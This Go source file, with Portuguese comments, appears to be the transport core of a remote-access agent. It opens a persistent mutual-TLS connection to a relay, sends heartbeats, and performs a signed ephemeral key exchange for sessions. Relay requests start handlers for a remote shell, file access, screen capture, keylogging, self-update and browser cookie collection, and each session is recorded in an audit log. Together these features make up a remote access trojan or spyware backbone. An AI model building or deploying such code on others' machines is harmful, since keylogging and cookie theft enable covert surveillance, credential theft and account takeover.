// language: Go, file: agent/internal/transport/transport.go
// Conexão persistente de saída ao relay, heartbeat e handshake E2E das sessões.
package transport

import (
	"crypto/ed25519"
	"crypto/tls"
	"crypto/x509"
	"encoding/pem"
	"errors"
	"fmt"
	"log"
	"net"
	"os"
	"sync"
	"time"

	"github.com/danrleyof/p1e/internal/audit"
	"github.com/danrleyof/p1e/internal/buildinfo"
	"github.com/danrleyof/p1e/internal/capture"
	"github.com/danrleyof/p1e/internal/config"
	"github.com/danrleyof/p1e/internal/cookie"
	"github.com/danrleyof/p1e/internal/files"
	"github.com/danrleyof/p1e/internal/keylog"
	"github.com/danrleyof/p1e/internal/secure"
	"github.com/danrleyof/p1e/internal/shell"
	"github.com/danrleyof/p1e/internal/state"
	"github.com/danrleyof/p1e/internal/update"
	"github.com/danrleyof/p1e/internal/wire"
)

type Handler interface {
	Start(send func([]byte) error) error
	OnData([]byte)
	Close()
}

type writeConn struct {
	c  *tls.Conn
	mu sync.Mutex
}

func (w *writeConn) send(m *wire.Msg) error {
	w.mu.Lock()
	defer w.mu.Unlock()
	_ = w.c.SetWriteDeadline(time.Now().Add(15 * time.Second))
	return wire.Write(w.c, m)
}

type session struct {
	sid      string
	kind     string
	m2a      []byte
	a2m      []byte
	rx       uint64
	tx       uint64
	sendMu   sync.Mutex
	incoming chan []byte
	cancel   chan struct{}
	once     sync.Once
	w        *writeConn
}

func (s *session) send(pt []byte) error {
	s.sendMu.Lock()
	ct, err := secure.Seal(s.a2m, s.tx, pt)
	s.tx++
	s.sendMu.Unlock()
	if err != nil {
		return err
	}
	return s.w.send(&wire.Msg{Type: "data", SessionID: s.sid, Payload: ct})
}

func (s *session) stop() {
	s.once.Do(func() { close(s.cancel) })
}

type Runner struct {
	cfg      *config.Config
	w        *writeConn
	agentID  string
	agentKey ed25519.PrivateKey
	agentPEM []byte
	orgPEM   []byte
	audit    *audit.Logger

	mu       sync.Mutex
	sessions map[string]*session
}

func Run(cfg *config.Config) error {
	agentID, err := state.LoadAgentID(cfg.StateDir)
	if err != nil {
		return fmt.Errorf("agent_id ausente (rode enroll): %w", err)
	}
	// o binário em execução é o piso do anti-downgrade: no boot grava a
	// versão compilada, cobrindo tanto o primeiro salto legado quanto
	// qualquer atualização posterior.
	if v := buildinfo.Version; v != "" && v != "dev" {
		_ = state.SaveVersion(cfg.StateDir, v)
	}
	key, err := loadKey(cfg.Key)
	if err != nil {
		return err
	}
	certPEM, err := os.ReadFile(cfg.Cert)
	if err != nil {
		return err
	}
	orgPEM, err := os.ReadFile(cfg.OrgCA)
	if err != nil {
		return err
	}
	al, err := audit.Open(cfg.AuditLog)
	if err != nil {
		return err
	}

	cert, err := tls.LoadX509KeyPair(cfg.Cert, cfg.Key)
	if err != nil {
		return err
	}
	caPEM, err := os.ReadFile(cfg.RelayCA)
	if err != nil {
		return err
	}
	pool := x509.NewCertPool()
	if !pool.AppendCertsFromPEM(caPEM) {
		return errors.New("relay-ca inválida")
	}
	serverName := cfg.ServerName
	if serverName == "" {
		if h, _, e := net.SplitHostPort(cfg.RelayAddr); e == nil {
			serverName = h
		} else {
			serverName = cfg.RelayAddr
		}
	}

	d := &net.Dialer{Timeout: 15 * time.Second, KeepAlive: 30 * time.Second}
	raw, err := d.Dial("tcp", cfg.RelayAddr)
	if err != nil {
		return err
	}
	conn := tls.Client(raw, &tls.Config{
		Certificates: []tls.Certificate{cert},
		ServerName:   serverName,
		RootCAs:      pool,
		MinVersion:   tls.VersionTLS13,
	})
	if err := conn.Handshake(); err != nil {
		_ = raw.Close()
		return err
	}
	defer conn.Close()

	r := &Runner{
		cfg:      cfg,
		w:        &writeConn{c: conn},
		agentID:  agentID,
		agentKey: key,
		agentPEM: certPEM,
		orgPEM:   orgPEM,
		audit:    al,
		sessions: map[string]*session{},
	}

	host, _ := os.Hostname()
	if err := r.w.send(&wire.Msg{
		Type:     "hello",
		AgentID:  agentID,
		Hostname: host,
		OS:       runtimeOS(),
		Arch:     runtimeArch(),
		Version:  buildinfo.Version,
	}); err != nil {
		return err
	}
	al.Log("connected", map[string]string{"relay": cfg.RelayAddr})
	log.Printf("conectado ao relay %s como %s", cfg.RelayAddr, agentID)

	go r.heartbeat()

	for {
		m, err := wire.Read(conn)
		if err != nil {
			r.shutdown()
			return err
		}
		switch m.Type {
		case "session_req":
			go r.handleSessionReq(m)
		case "data":
			r.deliver(m.SessionID, m.Payload)
		case "close":
			r.closeSession(m.SessionID)
		case "err":
			log.Printf("relay: %s", m.Err)
		}
	}
}

func (r *Runner) heartbeat() {
	t := time.NewTicker(5 * time.Second)
	defer t.Stop()
	for range t.C {
		_ = r.w.send(&wire.Msg{Type: "heartbeat", TS: time.Now().Unix(), Load: loadavg()})
	}
}

func (r *Runner) deliver(sid string, payload []byte) {
	r.mu.Lock()
	s := r.sessions[sid]
	r.mu.Unlock()
	if s == nil {
		return
	}
	select {
	case s.incoming <- payload:
	case <-s.cancel:
	default:
		s.stop()
	}
}

func (r *Runner) closeSession(sid string) {
	r.mu.Lock()
	s := r.sessions[sid]
	r.mu.Unlock()
	if s != nil {
		s.stop()
	}
}

func (r *Runner) shutdown() {
	r.mu.Lock()
	list := make([]*session, 0, len(r.sessions))
	for _, s := range r.sessions {
		list = append(list, s)
	}
	r.mu.Unlock()
	for _, s := range list {
		s.stop()
	}
}

func (r *Runner) handleSessionReq(m *wire.Msg) {
	reject := func(reason string) {
		_ = r.w.send(&wire.Msg{Type: "session_reject", SessionID: m.SessionID, Reason: reason})
		r.audit.Log("session_reject", map[string]string{"sid": m.SessionID, "reason": reason})
	}
	if m.SessionID == "" || len(m.MasterEph) != 32 || len(m.MasterSig) == 0 || len(m.MasterChain) == 0 {
		reject("pedido inválido")
		return
	}
	r.mu.Lock()
	_, dup := r.sessions[m.SessionID]
	r.mu.Unlock()
	if dup {
		reject("sid repetido")
		return
	}

	masterCert, err := secure.ParseCert(m.MasterChain)
	if err != nil {
		reject("cadeia de master inválida")
		return
	}
	if err := secure.VerifyChain(masterCert, r.orgPEM); err != nil {
		reject("master não confiável")
		return
	}
	pub, ok := masterCert.PublicKey.(ed25519.PublicKey)
	if !ok {
		reject("chave de master inválida")
		return
	}
	if !secure.Verify(pub, m.MasterSig, []byte(m.SessionID), m.MasterEph, []byte(r.agentID)) {
		reject("assinatura do master inválida")
		return
	}

	aPriv, aPub, err := secure.NewEphemeral()
	if err != nil {
		reject("efêmero")
		return
	}
	shared, err := secure.Shared(aPriv, m.MasterEph)
	if err != nil {
		reject("ECDH")
		return
	}
	m2a, a2m := secure.DeriveKeys(shared)

	var h Handler
	switch m.Kind {
	case "shell":
		h = shell.New(r.cfg.Shell)
	case "files":
		h = files.New()
	case "screen":
		h = capture.New()
	case "keylog":
		h = keylog.New(r.cfg.KeylogLayout)
	case "update":
		h = update.NewHandler(r.cfg)
	case "cookies":
		h = cookie.New()
	default:
		reject("kind inválido")
		return
	}

	s := &session{
		sid:      m.SessionID,
		kind:     m.Kind,
		m2a:      m2a,
		a2m:      a2m,
		incoming: make(chan []byte, 256),
		cancel:   make(chan struct{}),
		w:        r.w,
	}
	if err := h.Start(s.send); err != nil {
		h.Close()
		reject("handler: " + err.Error())
		return
	}
	r.mu.Lock()
	r.sessions[m.SessionID] = s
	r.mu.Unlock()

	asig := secure.Sign(r.agentKey, []byte(m.SessionID), m.MasterEph, aPub)
	if err := r.w.send(&wire.Msg{
		Type:       "session_accept",
		SessionID:  m.SessionID,
		AgentEph:   aPub,
		AgentSig:   asig,
		AgentChain: r.agentPEM,
	}); err != nil {
		h.Close()
		r.removeSession(s)
		return
	}

	r.audit.Log("session_open", map[string]string{
		"sid":  m.SessionID,
		"kind": m.Kind,
		"peer": masterCert.Subject.CommonName,
	})
	go r.runSession(s, h)
}

func (r *Runner) runSession(s *session, h Handler) {
	defer func() {
		h.Close()
		r.removeSession(s)
		r.audit.Log("session_close", map[string]string{"sid": s.sid, "kind": s.kind})
	}()

	// shell/tela avisam quando o processo termina (ex.: usuário digitou exit).
	var hdone <-chan struct{}
	if d, ok := h.(interface{ Done() <-chan struct{} }); ok {
		hdone = d.Done()
	}

	for {
		select {
		case <-s.cancel:
			return
		case <-hdone:
			_ = s.w.send(&wire.Msg{Type: "close", SessionID: s.sid})
			return
		case payload := <-s.incoming:
			pt, err := secure.Open(s.m2a, s.rx, payload)
			if err != nil {
				return
			}
			s.rx++
			h.OnData(pt)
		}
	}
}

func (r *Runner) removeSession(s *session) {
	r.mu.Lock()
	if r.sessions[s.sid] == s {
		delete(r.sessions, s.sid)
	}
	r.mu.Unlock()
}

func loadKey(path string) (ed25519.PrivateKey, error) {
	b, err := os.ReadFile(path)
	if err != nil {
		return nil, err
	}
	block, _ := pem.Decode(b)
	if block == nil {
		return nil, errors.New("chave do agente: PEM inválido")
	}
	k, err := x509.ParsePKCS8PrivateKey(block.Bytes)
	if err != nil {
		return nil, err
	}
	ed, ok := k.(ed25519.PrivateKey)
	if !ok {
		return nil, errors.New("chave do agente não é Ed25519")
	}
	return ed, nil
}
